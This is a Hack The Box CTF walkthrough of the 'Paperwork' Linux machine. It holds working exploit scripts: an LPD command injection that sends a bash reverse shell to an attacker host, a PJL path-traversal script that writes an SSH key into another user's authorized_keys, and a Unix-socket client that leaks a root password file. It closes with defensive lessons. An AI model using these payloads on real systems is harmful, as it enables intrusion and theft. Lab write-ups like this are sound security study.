# Hack The Box - Paperwork
![](images/11.png)
**Difficulty:** Easy  
**OS:** Linux  
**Key Concepts:** LPD Command Injection, PJL Path Traversal, SSH Key Injection, Unix Socket FD Leakage

## 1. Information Gathering

### Network Scanning

The first step was to identify the services running on the target machine.

```bash
sudo nmap -p- -Pn TARGET_IP
```

After finding the relevant ports, I performed a more detailed scan:

```bash
nmap -sC -sV -p22,80,1515 TARGET_IP
```

The following services were identified:

| Port | Service |
|---|---|
| 22 | SSH |
| 80 | HTTP |
| 1515 | LPD |

### Host Configuration

I added the target hostname to my local hosts file:

```bash
echo "TARGET_IP paperwork.htb" | sudo tee -a /etc/hosts
```

### Exploring the Web Application

I opened `http://paperwork.htb/` in the browser.

The website contained an Intake Portal that provided a downloadable ZIP file. After extracting the archive, I examined the included application files.

One particularly interesting component was the source code for the LPD service running on port 1515. This provided enough information to investigate how print jobs were handled.

---

## 2. Getting Initial Access Through LPD

### Source Code Analysis

While reviewing the LPD implementation, I came across the following code:

```python
subprocess.Popen(
    f"echo 'Archive: {job_name}' >> /tmp/archive.log",
    shell=True
)
```

The `job_name` variable was populated from the `J` field in the print control file.

There were two important security problems:

- The value originated from an external client.
- It was inserted directly into a shell command while `shell=True` was enabled.

This created an opportunity to inject additional shell commands through a specially constructed print job.

### Understanding the Request Sequence

The relevant LPD communication followed this pattern:

1. The client requests a new print job using byte `0x02`.
2. The server acknowledges the request.
3. The client sends a control file.
4. The server extracts the job name from the `J` field.
5. The application executes the command containing that value.

The vulnerable command execution happened when the server processed the supplied job name.

### Reverse Shell

I prepared a listener on my attacker machine:

```bash
nc -nvlp 4444
```

Attacker terminal:

```text
iamwhoiam@iamwhoiam:~$
```

I then used this Python script to submit a crafted control file.

```python
import socket

TARGET = "TARGET_IP"
PORT = 1515

LHOST = "YOUR_VPN_IP"
LPORT = 4444

# Command to connect back to the attacker
cmd = f"bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'"

# Inject shell commands through the job name
job_name = f"test'; {cmd} ; echo '"

control_content = f"J{job_name}\nHattacker\n"
control_bytes = control_content.encode()

size = len(control_bytes)

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET, PORT))

# Request a print job
s.send(b"\x02\n")

# Send the control-file header
header = f"\x02{size} cfA001\n".encode()
s.send(header)

print("ACK header:", s.recv(1024))

# Send the crafted control file
s.send(control_bytes)

print("ACK final:", s.recv(1024))

s.close()
```

Once the server processed the malicious job name, the reverse shell connected to my listener.

**Initial foothold obtained:** `lp`

---

## 3. Moving from lp to archivist

### Local Enumeration

With the initial shell, I started checking the local environment.

First, I identified accounts configured with Bash:

```bash
cat /etc/passwd | grep /bin/bash
```

The relevant accounts were `root` and `archivist`.

Next, I checked the local listening ports:

```bash
netstat -tuln
```

This revealed another service listening on port `9100`. It was accessible locally but was not exposed in the external port scan.

Port 9100 is commonly used by HP JetDirect printers. The service supported PJL commands, which made it possible to inspect its functionality.

### Examining the JetDirect Service

I queried the printer identification information:

```bash
printf '@PJL INFO ID\r\n' | nc 127.0.0.1 9100
```

The response identified the device as:

```text
HP LASERJET 4ML
```

I then checked the filesystem information:

```bash
printf '@PJL INFO FILESYS\r\n' | nc 127.0.0.1 9100
```

The response indicated that the filesystem supported read and write operations.

To inspect its contents:

```bash
printf '@PJL FSDIRLIST NAME="0:"\r\n' | nc 127.0.0.1 9100
```

The listing contained:

```text
jetdirect.py
logs/
```

The Python file appeared to contain the service implementation, so I retrieved it:

```bash
printf '@PJL FSUPLOAD NAME="0:jetdirect.py"\r\n' | nc 127.0.0.1 9100
```

### The Path Traversal Bug

The source contained this function:

```python
def _translate(self, path):
    clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
    return os.path.normpath(os.path.join(self._root, clean))
```

The function attempted to clean the supplied path, but it did not reject `..` directory traversal sequences.

Consequently, a request could access locations outside the printer's intended root directory.

Consider this input:

```text
0:/../.ssh/authorized_keys
```

After the function processes it, the resulting path becomes:

```text
/home/archivist/.ssh/authorized_keys
```

This is outside the printer directory.

Another important part of the implementation was the file-writing logic:

```python
os.makedirs(dirname, exist_ok=True)
open(target, "wb")
```

Because missing directories could be created and the destination file could be overwritten, the path traversal could be used to place an SSH public key in the `archivist` account's home directory.

### Writing an SSH Public Key

**1. Generate a key pair on the attacker machine.**

```bash
ssh-keygen -t rsa -b 4096 -f ~/.ssh/pwn_key -N ""
```

Display the public key:

```bash
cat ~/.ssh/pwn_key.pub
```

**2. Create the exploit script on the target machine.**

While connected as `lp`:

```bash
nano /tmp/exploit.py
```

Use the following Python code:

```python
import socket

# Replace this with your actual public key
pub = b"ssh-rsa AAAA...your_key_here... attacker@machine\n"

name = b'0:/../.ssh/authorized_keys'

job = (
    b'@PJL FSDOWNLOAD NAME="' +
    name +
    b'" SIZE=' +
    str(len(pub)).encode() +
    b'\r\n'
)

s = socket.socket()
s.connect(("127.0.0.1", 9100))

s.sendall(job + pub)

print(s.recv(1024))

s.close()
```

Run the script:

```bash
python3 /tmp/exploit.py
```

A successful operation should return:

```text
OK
```

**3. Confirm that the key was written.**

```bash
printf '@PJL FSUPLOAD NAME="0:/../.ssh/authorized_keys"\r\n' | nc 127.0.0.1 9100
```

The output should include the public key.

**4. SSH into the archivist account.**

On the attacker machine:

```bash
chmod 600 ~/.ssh/pwn_key
```

Connect using the generated private key:

```bash
ssh -i ~/.ssh/pwn_key archivist@TARGET_IP
```

We now have access to the target as `archivist`.

### User Flag

```bash
cat /home/archivist/user.txt
```

**Troubleshooting note:** The `FSDOWNLOAD` request header must contain `NAME` before `SIZE`. Reversing these fields can result in `FILEERROR=1`.

---

## 4. Root Privilege Escalation

### Discovering the Paperwork Daemon

After obtaining the `archivist` shell, I continued enumerating running processes.

```bash
ps aux | grep paper
```

The output revealed a daemon running as root:

```text
/usr/bin/paperwork-daemon
```

Inspection of its implementation revealed an issue involving Unix socket communication and privileged file descriptors.

### How the FD Leakage Works

During startup, the daemon opens an administrative configuration file:

```python
admin_fd = os.open(
    "/etc/paperwork/admin_pins.conf",
    os.O_RDONLY
)
```

The daemon keeps the resulting file descriptor open.

It also creates a management socket:

```python
socket_path = "/run/paperwork/mgmt.sock"

os.chmod(socket_path, 0o660)
os.chown(socket_path, 0, 1000)
```

The socket permissions allow the `archivist` account, which belongs to group ID 1000, to connect.

The interesting behaviour occurs when the daemon detects suspicious commands in its log file. It switches to Forensic Mode and sends file descriptors to the connected client using the `SCM_RIGHTS` mechanism.

The relevant source code was:

```python
evidence_bundle = array.array("i", [log_fd, admin_fd])

conn.sendmsg(
    [msg],
    [(socket.SOL_SOCKET, socket.SCM_RIGHTS, evidence_bundle)]
)
```

`SCM_RIGHTS` is a Unix socket feature that allows processes to pass open file descriptors between one another.

Since the daemon opened the administrative file as root, transferring its descriptor to a lower-privileged process could expose information that the recipient could not normally read through the filesystem.

### Triggering the Forensic Behaviour

The daemon monitors its logs for suspicious command patterns.

I used the local JetDirect service to submit a request containing the keyword `FSQUERY`:

```bash
python3 -c "
import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('127.0.0.1', 9100))

s.send(b'@PJL FSQUERY NAME=\"0:\"\\r\\n')

print(s.recv(1024))
s.close()
"
```

This generated the log entry required to trigger the daemon's special behaviour.

### Extracting the File Descriptors

I created another Python script to communicate with the management socket and receive the transferred descriptors.

```bash
nano root.py
```

The script:

```python
import socket
import array
import os

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock")

# Receive data and ancillary information
msg, ancdata, _, _ = s.recvmsg(
    4096,
    socket.CMSG_LEN(2 * 4)
)

# Extract received file descriptors
fds = array.array("i")

for _, _, data in ancdata:
    if len(data) >= 4:
        fds.frombytes(data)

# Read data through each descriptor
for fd in fds:
    print(os.pread(fd, 4096, 0).decode())
```

Execute it:

```bash
python3 root.py
```

The leaked file descriptor provided access to the administrative configuration data, including the `ADMIN_PASSWORD` entry.

### Switching to Root

With the recovered password, I switched to the root account:

```bash
su - root
```

After entering the password, I verified the current identity:

```bash
whoami
```

Expected output:

```text
root
```

### Root Flag

```bash
cat /root/root.txt
```
![](images/21.png)
---

## 5. Lessons Learned

This machine demonstrated how multiple small implementation mistakes can combine into a complete system compromise.

| Vulnerability | Security Impact |
|---|---|
| LPD command injection | Remote command execution |
| JetDirect path traversal | Unauthorized file writing |
| SSH key injection | Access to another local account |
| Unix socket FD leakage | Exposure of root-accessible file contents |

### Recommended Defences

1. Never insert untrusted input directly into shell commands.
2. Validate and sanitize print job metadata before processing it.
3. Resolve file paths and verify that they remain inside the permitted directory.
4. Restrict printer filesystem write operations.
5. Protect Unix management sockets with appropriate permissions and authentication.
6. Avoid sending privileged file descriptors to untrusted clients.
7. Close sensitive descriptors when they are no longer needed.

---

## 6. Final Attack Chain

```text
HTTP Source Code Download
          |
          v
LPD Command Injection
          |
          v
       lp Shell
          |
          v
JetDirect Path Traversal
          |
          v
SSH Public Key Injection
          |
          v
    archivist Shell
          |
          v
Trigger Forensic Mode
          |
          v
Unix Socket FD Leakage
          |
          v
Recover Admin Password
          |
          v
       Root Access
```

**Target:** Paperwork  
**Platform:** Hack The Box  
**Difficulty:** Easy  
**OS:** Linux
